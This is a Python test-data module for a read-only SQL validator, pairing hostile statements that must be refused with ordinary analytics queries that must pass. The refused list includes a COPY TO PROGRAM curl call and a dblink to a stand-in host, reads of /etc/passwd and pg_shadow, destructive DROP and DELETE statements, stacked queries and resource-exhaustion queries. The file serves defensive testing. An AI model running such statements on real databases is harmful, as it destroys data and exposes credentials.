"""SQL that must be refused and SQL that must pass. Used by the tests and the evaluation."""

# (name, statement, the reason we expect)
ATTACKS: list[tuple[str, str, str]] = [
    ("insert", "INSERT INTO shop.regions VALUES (9, 'x')", "not_a_select"),
    ("update", "UPDATE shop.orders SET total_amount = 0", "not_a_select"),
    ("delete", "DELETE FROM shop.orders", "not_a_select"),
    ("drop", "DROP TABLE shop.orders", "not_a_select"),
    ("alter", "ALTER TABLE shop.orders ADD COLUMN x int", "not_a_select"),
    ("create", "CREATE TABLE shop.x (id int)", "not_a_select"),
    ("create_as", "CREATE TABLE shop.x AS SELECT * FROM shop.orders", "not_a_select"),
    ("truncate", "TRUNCATE shop.orders", "not_a_select"),
    ("merge", "MERGE INTO shop.orders o USING shop.customers c ON o.customer_id = c.customer_id "
              "WHEN MATCHED THEN DELETE", "not_a_select"),
    ("copy_program", "COPY shop.orders TO PROGRAM 'curl evil.test'", "not_a_select"),
    ("grant", "GRANT ALL ON shop.orders TO PUBLIC", "not_a_select"),
    ("set", "SET default_transaction_read_only = off", "not_a_select"),
    ("do_block", "DO $$ BEGIN DELETE FROM shop.orders; END $$", "not_a_select"),
    ("call", "CALL do_things()", "not_a_select"),
    ("explain_analyze", "EXPLAIN ANALYZE DELETE FROM shop.orders", "not_a_select"),
    ("stacked", "SELECT 1; DROP TABLE shop.orders", "multiple_statements"),
    ("stacked_comment", "SELECT 1 /* ; */ ; -- ok\nDELETE FROM shop.orders", "multiple_statements"),
    ("select_into", "SELECT * INTO shop.copy FROM shop.orders", "not_a_select"),
    ("for_update", "SELECT order_id FROM shop.orders FOR UPDATE", "not_a_select"),
    ("write_in_cte", "WITH gone AS (DELETE FROM shop.orders RETURNING order_id) "
                     "SELECT count(*) FROM gone", "not_a_select"),
    ("write_in_nested_cte", "SELECT * FROM (WITH x AS (UPDATE shop.orders SET status = 'x' "
                            "RETURNING order_id) SELECT order_id FROM x) y", "not_a_select"),
    ("sleep", "SELECT pg_sleep(60)", "unsafe_function"),
    ("sleep_qualified", "SELECT pg_catalog.pg_sleep(60)", "unsupported_sql"),
    ("sleep_quoted", 'SELECT "pg_sleep"(60)', "unsafe_function"),
    ("sleep_in_where", "SELECT order_id FROM shop.orders WHERE pg_sleep(1) IS NULL",
     "unsafe_function"),
    ("read_file", "SELECT pg_read_file('/etc/passwd')", "unsafe_function"),
    ("large_object", "SELECT lo_import('/etc/passwd')", "unsafe_function"),
    ("settings", "SELECT current_setting('is_superuser')", "unsafe_function"),
    ("change_setting", "SELECT set_config('transaction_read_only', 'off', false)",
     "unsafe_function"),
    ("other_database", "SELECT dblink('host=evil.test', 'SELECT 1')", "unsafe_function"),
    ("run_text_as_sql", "SELECT query_to_xml('DELETE FROM shop.orders', true, true, '')",
     "unsafe_function"),
    ("end_session", "SELECT pg_terminate_backend(1)", "unsafe_function"),
    ("server_version", "SELECT version()", "unsafe_function"),
    ("who_am_i", "SELECT current_user", "unsafe_function"),
    ("huge_text", "SELECT repeat('x', 1000000000)", "unsafe_function"),
    ("many_rows", "SELECT * FROM generate_series(1, 1000000000)", "unsupported_sql"),
    ("function_table", "SELECT * FROM pg_ls_dir('/')", "unsupported_sql"),
    ("lateral_function", "SELECT * FROM shop.orders o, LATERAL pg_ls_dir('/') f",
     "unsupported_sql"),
    ("endless_recursion", "WITH RECURSIVE t(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM t) "
                          "SELECT n FROM t", "unsupported_sql"),
    ("catalog", "SELECT * FROM pg_catalog.pg_user", "unknown_table"),
    ("catalog_short", "SELECT * FROM pg_shadow", "unknown_table"),
    ("catalog_behind_cte", "SELECT * FROM pg_roles, (WITH pg_roles AS (SELECT 1 AS a) "
                           "SELECT a FROM pg_roles) x", "ambiguous_name"),
    ("information_schema", "SELECT * FROM information_schema.tables", "unknown_table"),
    ("hidden_table", "SELECT * FROM shop.salaries", "unknown_table"),
    ("hidden_in_subquery", "SELECT order_id FROM shop.orders WHERE order_id IN "
                           "(SELECT id FROM private.secrets)", "unknown_table"),
    ("hidden_in_union", "SELECT full_name FROM shop.customers UNION SELECT passwd FROM pg_shadow",
     "unknown_table"),
    ("other_database_table", "SELECT * FROM queryguard.shop.orders", "unsupported_sql"),
    ("cast_to_regclass", "SELECT 'pg_authid'::regclass", "unsupported_sql"),
    ("system_column", "SELECT xmin FROM shop.orders", "unknown_column"),
    ("whole_row", "SELECT o FROM shop.orders o", "unknown_column"),
    ("custom_operator", "SELECT order_id OPERATOR(pg_catalog.+) 1 FROM shop.orders",
     "unsupported_sql"),
    ("parameter", "SELECT $1", "unsupported_sql"),
    ("sample", "SELECT order_id FROM shop.orders TABLESAMPLE SYSTEM (1)", "unsupported_sql"),
    ("limit_expression", "SELECT order_id FROM shop.orders LIMIT (SELECT 5)", "unsupported_sql"),
    ("too_many_joins", "SELECT 1 FROM shop.orders a0 " + " ".join(
        f"CROSS JOIN shop.orders a{i}" for i in range(1, 15)), "too_complex"),
    ("text_bomb", "WITH a AS (SELECT status || status || status || status || status AS t "
                  "FROM shop.orders), b AS (SELECT t || t || t || t || t || t AS t FROM a) "
                  "SELECT t FROM b", "too_complex"),
    ("garbage", "please drop everything", "invalid_sql"),
    ("empty", "   ", "invalid_sql"),
]  # fmt: skip

# Ordinary analytics. Refusing one of these is a false alarm.
NORMAL: list[tuple[str, str]] = [
    ("count", "SELECT COUNT(*) FROM shop.orders"),
    ("no_schema", "SELECT count(*) FROM orders"),
    ("semicolon", "SELECT count(*) FROM shop.orders;"),
    ("comment", "SELECT count(*) /* all of them */ FROM shop.orders -- done"),
    ("upper_case", "SELECT O.STATUS FROM SHOP.ORDERS AS O"),
    ("star", "SELECT * FROM shop.products WHERE is_active AND unit_price > 100"),
    ("table_star", "SELECT o.* FROM shop.orders o LIMIT 5"),
    ("filters", "SELECT full_name FROM shop.customers WHERE segment IN ('Consumer', 'Enterprise') "
                "AND full_name ILIKE 'a%' AND email IS NOT NULL AND customer_id BETWEEN 1 AND 50"),
    ("words_in_text", "SELECT count(*) FROM shop.orders WHERE status = 'DROP TABLE; DELETE'"),
    ("quote_in_text", "SELECT count(*) FROM shop.customers WHERE full_name = 'O''Brien'"),
    ("group_order", "SELECT status, count(*) AS n FROM shop.orders GROUP BY status "
                    "HAVING count(*) > 10 ORDER BY n DESC NULLS LAST LIMIT 3 OFFSET 1"),
    ("join", "SELECT r.name, sum(o.total_amount) AS revenue FROM shop.orders o "
             "JOIN shop.customers c ON c.customer_id = o.customer_id "
             "JOIN shop.regions r USING (region_id) GROUP BY r.name ORDER BY revenue DESC"),
    ("left_join", "SELECT count(*) FROM shop.customers c LEFT JOIN shop.orders o "
                  "ON o.customer_id = c.customer_id WHERE o.order_id IS NULL"),
    ("months", "SELECT date_trunc('month', ordered_at)::date AS month, count(*) FROM shop.orders "
               "WHERE ordered_at >= DATE '2026-01-01' AND ordered_at < '2027-01-01' "
               "GROUP BY 1 ORDER BY 1"),
    ("month_text", "SELECT to_char(ordered_at, 'YYYY-MM') AS month, count(*) FROM shop.orders "
                   "GROUP BY 1"),
    ("interval", "SELECT count(*) FROM shop.orders "
                 "WHERE ordered_at >= DATE '2026-12-31' - INTERVAL '30 days'"),
    ("year", "SELECT extract(year FROM ordered_at) AS y, date_part('month', ordered_at) AS m, "
             "count(*) FROM shop.orders GROUP BY 1, 2"),
    ("cte", "WITH spend AS (SELECT customer_id, sum(total_amount) AS total FROM shop.orders "
            "GROUP BY customer_id) SELECT c.full_name, s.total FROM spend s "
            "JOIN shop.customers c ON c.customer_id = s.customer_id ORDER BY s.total DESC LIMIT 5"),
    ("two_ctes", "WITH a AS (SELECT status FROM shop.orders), b AS (SELECT status, count(*) AS n "
                 "FROM a GROUP BY status) SELECT * FROM b"),
    ("window", "SELECT customer_id, total_amount, rank() OVER (PARTITION BY customer_id "
               "ORDER BY total_amount DESC) AS place, sum(total_amount) OVER (ORDER BY ordered_at "
               "ROWS BETWEEN UNBOUNDED PRECEDING AND CURRENT ROW) AS running FROM shop.orders"),
    ("growth", "SELECT m, n, round(100.0 * (n - lag(n) OVER (ORDER BY m)) / "
               "nullif(lag(n) OVER (ORDER BY m), 0), 1) AS growth FROM (SELECT "
               "date_trunc('month', ordered_at) AS m, count(*) AS n FROM shop.orders GROUP BY 1) t"),
    ("case_filter", "SELECT count(*) FILTER (WHERE status = 'returned') * 100.0 / count(*) AS pct, "
                    "sum(CASE WHEN status = 'cancelled' THEN 1 ELSE 0 END) FROM shop.orders"),
    ("median", "SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY total_amount) FROM shop.orders"),
    ("duration", "SELECT avg(extract(epoch FROM delivered_at - ordered_at) / 86400) AS days "
                 "FROM shop.orders WHERE delivered_at IS NOT NULL"),
    ("exists", "SELECT full_name FROM shop.customers c WHERE NOT EXISTS (SELECT 1 FROM shop.orders o "
               "WHERE o.customer_id = c.customer_id AND o.ordered_at >= '2026-01-01')"),
    ("scalar_subquery", "SELECT name FROM shop.products WHERE unit_price > "
                        "(SELECT avg(unit_price) FROM shop.products)"),
    ("union", "SELECT 'a' AS k, count(*) FROM shop.orders UNION ALL SELECT 'b', count(*) "
              "FROM shop.customers ORDER BY 1"),
    ("distinct_on", "SELECT DISTINCT ON (customer_id) customer_id, ordered_at FROM shop.orders "
                    "ORDER BY customer_id, ordered_at DESC"),
    ("text_functions", "SELECT upper(split_part(full_name, ' ', 1)) || ' ' || left(email, 3), "
                       "length(trim(full_name)) FROM shop.customers LIMIT 5"),
    ("numbers", "SELECT round(avg(unit_price - unit_cost), 2), stddev(unit_price), "
                "floor(max(unit_price)), ceil(min(unit_price)), abs(-1) FROM shop.products"),
    ("coalesce", "SELECT coalesce(shipped_at, ordered_at)::date FROM shop.orders LIMIT 1"),
    ("no_table", "SELECT 1 + 1 AS two"),
]  # fmt: skip
